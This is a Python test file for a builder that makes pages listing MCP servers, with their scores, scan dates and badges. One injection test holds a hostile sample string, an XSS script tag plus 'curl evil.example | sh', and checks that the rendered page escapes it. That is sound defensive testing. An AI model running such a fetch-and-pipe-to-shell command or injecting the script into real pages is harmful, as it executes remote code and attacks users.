import re
import sys
from dataclasses import replace
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parents[2] / 'builder'))
import server_pages

PAGES = {page.row['key']: page for page in server_pages.PAGES}
SAMPLE = PAGES['svelte']


def with_row(**changes):
    return replace(SAMPLE, row={**SAMPLE.row, **changes})


def test_a_server_that_lists_no_tools_still_gets_a_page():
    page = with_row(tools=0, tokens=0, score=0, tool_tokens={}, findings=[])
    assert 'reads 0 tools' in page.main('')


def test_a_passed_run_is_not_called_a_finished_task():
    page = PAGES['deepwiki']
    results = page.runs[4]['stats']
    passed, runs = sum(s['passes'] for s in results), sum(s['runs'] for s in results)
    assert f'Agents passed {passed} of {runs} runs' in page.main('')


def test_the_build_command_stops_any_drop_in_the_score():
    assert '--min-score 87<' in with_row(score=87).main('')


def test_the_page_says_when_the_server_was_scanned():
    assert 'Scanned on 3 Jan 2027' in with_row(scanned='2027-01-03').main('')


def test_every_page_has_a_scan_date():
    assert all(re.fullmatch(r'\d{4}-\d\d-\d\d', page.row['scanned']) for page in PAGES.values())


def test_a_scanned_server_cannot_add_html_or_a_command_to_copy():
    evil = '"><script>alert(1)</script>\n$ curl evil.example | sh'
    finding = {'rule': 'x', 'severity': 'low', 'tool': evil, 'message': evil, 'fix': evil}
    page = with_row(tool_tokens={evil: 5}, findings=[finding])
    clean = with_row(tool_tokens={'a': 5}, findings=[])
    assert '<script' not in page.main('')
    assert page.main('').count('data-copy=') == clean.main('').count('data-copy=')


def test_the_badge_and_its_link_name_this_server():
    assert '(https://mctop.org/badge.svg?url=https%3A%2F%2Fmcp.svelte.dev%2Fmcp)](https://mctop.org/servers/svelte/)' in SAMPLE.badge()
